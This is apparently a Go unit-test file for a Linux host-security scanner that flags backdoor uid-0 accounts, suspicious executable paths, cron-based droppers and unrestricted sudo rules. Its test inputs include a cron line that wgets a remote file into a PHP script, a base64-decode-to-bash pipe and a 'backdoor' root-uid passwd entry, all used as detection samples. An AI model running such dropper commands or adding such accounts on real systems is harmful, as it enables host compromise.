package security

import (
	"os"
	"path/filepath"
	"testing"
)

func TestParsePasswdUsers(t *testing.T) {
	raw := "root:x:0:0:root:/root:/bin/bash\nsysroot:x:0:0:backdoor:/var/lib/sysroot:/bin/bash\nwww-data:x:33:33::/var/www:/usr/sbin/nologin\n"
	users := parsePasswdUsers(raw)
	if users["root"] != 0 {
		t.Fatalf("expected root uid 0, got %d", users["root"])
	}
	if users["sysroot"] != 0 {
		t.Fatalf("expected sysroot uid 0, got %d", users["sysroot"])
	}
	if users["www-data"] != 33 {
		t.Fatalf("expected www-data uid 33, got %d", users["www-data"])
	}
}

func TestIsSuspiciousExePath(t *testing.T) {
	cases := []struct {
		exe  string
		want bool
	}{
		{"/usr/sbin/sshd", false},
		{"/home/puske2737/public_html/gs (deleted)", true},
		{"/tmp/cp_rbash", true},
		{"/var/tmp/.reflux", true},
		{"/dev/shm/payload", true},
		{"/home/puske2737/.config/htop/defunct", true},
	}
	for _, tc := range cases {
		if got := isSuspiciousExePath(tc.exe); got != tc.want {
			t.Errorf("isSuspiciousExePath(%q) = %v, want %v", tc.exe, got, tc.want)
		}
	}
}

func TestDropperRegex(t *testing.T) {
	if !reDropperLine.MatchString("* * * * * wget -qO /home/a/wp-cronz.php https://kargotakibi.org/1111.txt") {
		t.Fatal("expected wget php dropper to match")
	}
	if !reDropperLine.MatchString("echo Zm9v | base64 -d | bash") {
		t.Fatal("expected base64 pipe bash to match")
	}
	if reDropperLine.MatchString("0 3 * * * /usr/local/bin/backup.sh") {
		t.Fatal("did not expect normal backup cron to match")
	}
}

func TestDecodeProcHexIP(t *testing.T) {
	// 127.0.0.1 in little endian hex is 0100007F
	if got := decodeProcHexIP("0100007F", false); got != "127.0.0.1" {
		t.Fatalf("got %q, want 127.0.0.1", got)
	}
	if !isLoopbackOrAny("127.0.0.1") {
		t.Fatal("expected 127.0.0.1 to be loopback")
	}
	if isLoopbackOrAny("77.216.247.100") {
		t.Fatal("did not expect public IP to be loopback")
	}
}

func TestCollectHostPostureRuns(t *testing.T) {
	tmp := t.TempDir()
	// Ensure helper functions don't panic on empty dirs
	_ = os.WriteFile(filepath.Join(tmp, "dummy"), []byte("ok"), 0644)
	rep := CollectHostPosture(true)
	if rep.TotalCount == 0 || rep.TotalCount != rep.PassedCount+rep.FailedCount {
		t.Fatalf("unexpected report counts: %+v", rep)
	}
	if rep.Score < 0 || rep.Score > 100 {
		t.Fatalf("score out of range: %d", rep.Score)
	}
}

func TestIsUnrestrictedSudoLine(t *testing.T) {
	if isUnrestrictedSudoLine("pantau ALL=(root) NOPASSWD:/usr/bin/ss, /usr/bin/systemctl") {
		t.Fatal("restricted pantau sudoers rule should NOT be flagged as NOPASSWD: ALL")
	}
	if !isUnrestrictedSudoLine("%wheel ALL=(ALL) NOPASSWD: ALL") {
		t.Fatal("unrestricted NOPASSWD: ALL rule should be flagged")
	}
	if !isUnrestrictedSudoLine("deploy ALL=(ALL) NOPASSWD: /usr/bin/id, ALL") {
		t.Fatal("comma-separated ALL command should be flagged")
	}
}
